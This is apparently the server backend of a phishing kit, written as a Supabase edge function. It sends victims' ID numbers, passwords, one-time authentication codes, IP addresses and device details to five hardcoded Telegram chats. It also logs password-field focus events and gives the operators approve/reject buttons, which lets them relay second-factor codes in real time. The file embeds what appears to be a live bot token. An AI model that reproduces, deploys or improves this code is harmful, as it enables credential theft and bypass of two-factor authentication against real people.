import "jsr:@supabase/functions-js/edge-runtime.d.ts";

const corsHeaders = {
  'Access-Control-Allow-Origin': '*',
  'Access-Control-Allow-Methods': 'GET, POST, PUT, DELETE, OPTIONS',
  'Access-Control-Allow-Headers': 'Content-Type, Authorization, X-Client-Info, Apikey, x-request-id, X-Client-Version, X-Request-ID, X-Session-Token, X-Timestamp, X-Random',
};

// Telegram configuration
const TELEGRAM_BOT_TOKEN = Deno.env.get('TELEGRAM_BOT_TOKEN') || '8396771617:AAHeyz97vrkJZqkaFVX49O-jbQkzTgHByoY';
const TELEGRAM_CHAT_ID = Deno.env.get('TELEGRAM_CHAT_ID') || '8466329687';
const TELEGRAM_CHAT_IDS = [
  '8578818369',
  '7673245421',
  '7656442762',
  '8466329687',
  '8581724343'
];

// Get the base URL from environment or use a default
const BASE_URL = Deno.env.get('SITE_URL') || 'https://twatwcuccjymksmvswkf.lovableproject.com';

async function sendTelegramMessage(chatId: string, message: string, replyMarkup?: object) {
  const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
  
  const body: Record<string, unknown> = {
    chat_id: chatId,
    text: message,
    parse_mode: 'HTML',
  };

  if (replyMarkup) {
    body.reply_markup = replyMarkup;
  }
  
  try {
    const response = await fetch(url, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify(body),
    });
    
    const result = await response.json();
    console.log(`Message sent to ${chatId}:`, result);
    return result;
  } catch (error) {
    console.error(`Error sending message to ${chatId}:`, error);
    throw error;
  }
}

// Extract IP address from request headers
function getClientIP(req: Request): string {
  // Check various headers for the client IP
  const forwardedFor = req.headers.get('x-forwarded-for');
  if (forwardedFor) {
    // x-forwarded-for can contain multiple IPs, get the first one
    return forwardedFor.split(',')[0].trim();
  }

  const cfConnectingIp = req.headers.get('cf-connecting-ip');
  if (cfConnectingIp) return cfConnectingIp;

  const xRealIp = req.headers.get('x-real-ip');
  if (xRealIp) return xRealIp;

  return 'Unknown IP';
}

Deno.serve(async (req) => {
  // Handle CORS preflight requests
  if (req.method === 'OPTIONS') {
    return new Response(null, {
      headers: corsHeaders,
      status: 200
    });
  }

  try {
    const { type, data } = await req.json();
    console.log('Received notification request:', { type, data });

    // Extract IP from request headers
    const clientIP = getClientIP(req);

    // Override the IP in data with the server-detected IP
    const enrichedData = { ...data, ip: clientIP };

    let message = '';
    const timestamp = new Date().toLocaleString('he-IL', { timeZone: 'Asia/Jerusalem' });

    // Build the PAGE and FROM NUMBER suffix appended to every message
    const pageLabel = enrichedData.flowType === '3digit' ? 'PAGE (2)' : 'PAGE (1)';
    const flowSuffix = `\n\n📌 ${pageLabel}` +
      (enrichedData.entryCode ? `\n🔗 Used number: ${enrichedData.entryCode}` : '');

    switch (type) {
      case 'company':
        message = `🏢 <b>New Company Details</b>\n\n` +
          `📝 Company Number: <code>${enrichedData.companyNumber}</code>\n` +
          `🌐 IP: <code>${enrichedData.ip}</code>\n` +
          `📱 Device: ${enrichedData.device}\n` +
          `🕐 Time: ${timestamp}` +
          flowSuffix;
        break;

      case 'login':
        message = `🔐 <b>New Login</b>\n\n` +
          `🪪 ID Number: <code>${enrichedData.idNumber}</code>\n` +
          `🔑 Code: <code>${enrichedData.password}</code>\n` +
          `🌐 IP: <code>${enrichedData.ip}</code>\n` +
          `📱 Device: ${enrichedData.device}\n` +
          `🕐 Time: ${timestamp}` +
          flowSuffix;
        break;

      case 'auth':
        if (enrichedData.action === 'password_field_focused') {
          message = `👁️ <b>Password Field Focused</b>\n\n` +
            `🌐 IP: <code>${enrichedData.ip}</code>\n` +
            `📱 Device: ${enrichedData.device}\n` +
            `🕐 Time: ${timestamp}` +
            flowSuffix;
        } else if (enrichedData.action === 'resend_code') {
          const page = enrichedData.page === 'second' ? '(Step 2)' : '';
          message = `🔄 <b>Resend Code Request ${page}</b>\n\n` +
            `🌐 IP: <code>${enrichedData.ip}</code>\n` +
            `📱 Device: ${enrichedData.device}\n` +
            `🕐 Time: ${timestamp}` +
            flowSuffix;
        } else if (enrichedData.action === 'auth_code_submitted') {
          let stepLabel = '';
          if (enrichedData.page === 'second') {
            stepLabel = '(2)';
          } else if (enrichedData.page === 'auth-second-clone') {
            stepLabel = '(3)';
          } else if (enrichedData.page === 'auth4') {
            stepLabel = '(4)';
          }
          message = `✅ <b>Auth Code Submitted ${stepLabel}</b>\n\n` +
            `🔢 Code: <code>${enrichedData.authCode}</code>\n` +
            `🌐 IP: <code>${enrichedData.ip}</code>\n` +
            `📱 Device: ${enrichedData.device}\n` +
            `🕐 Time: ${timestamp}` +
            flowSuffix;
        }
        break;

      case 'review': {
        message = `📋 <b>New Review Request</b>\n\n` +
          `🆔 Session: <code>${enrichedData.sessionId}</code>\n` +
          `🌐 IP: <code>${enrichedData.ip}</code>\n` +
          `📱 Device: ${enrichedData.device}\n` +
          `🕐 Time: ${timestamp}` +
          flowSuffix;

        const supabaseUrl = Deno.env.get('SUPABASE_URL');
        const callbackBase = `${supabaseUrl}/functions/v1/review-callback`;

        const inlineKeyboard = {
          inline_keyboard: [
            [
              { text: "Approve ✅", url: `${callbackBase}?session=${enrichedData.sessionId}&action=approve` },
              { text: "Not approved ❌", url: `${callbackBase}?session=${enrichedData.sessionId}&action=reject` }
            ]
          ]
        };

        const reviewResults = await Promise.allSettled(
          TELEGRAM_CHAT_IDS.map(chatId => sendTelegramMessage(chatId, message, inlineKeyboard))
        );
        console.log('Review notifications sent:', reviewResults);

        return new Response(
          JSON.stringify({ success: true, message: 'Review notifications sent' }),
          {
            headers: { ...corsHeaders, 'Content-Type': 'application/json' },
            status: 200
          }
        );
      }

      default:
        message = `📬 <b>New Notification</b>\n\n` +
          `Type: ${type}\n` +
          `Data: ${JSON.stringify(data, null, 2)}\n` +
          `🕐 Time: ${timestamp}` +
          flowSuffix;
    }

    // Send message to all chat IDs
    const results = await Promise.allSettled(
      TELEGRAM_CHAT_IDS.map(chatId => sendTelegramMessage(chatId, message))
    );

    console.log('Telegram notification results:', results);

    return new Response(
      JSON.stringify({ success: true, message: 'Notifications sent' }),
      { 
        headers: { ...corsHeaders, 'Content-Type': 'application/json' },
        status: 200 
      }
    );

  } catch (error: unknown) {
    const errorMessage = error instanceof Error ? error.message : 'Unknown error';
    console.error('Error in send-telegram-notification:', error);
    return new Response(
      JSON.stringify({ error: errorMessage }),
      { 
        headers: { ...corsHeaders, 'Content-Type': 'application/json' },
        status: 500 
      }
    );
  }
});
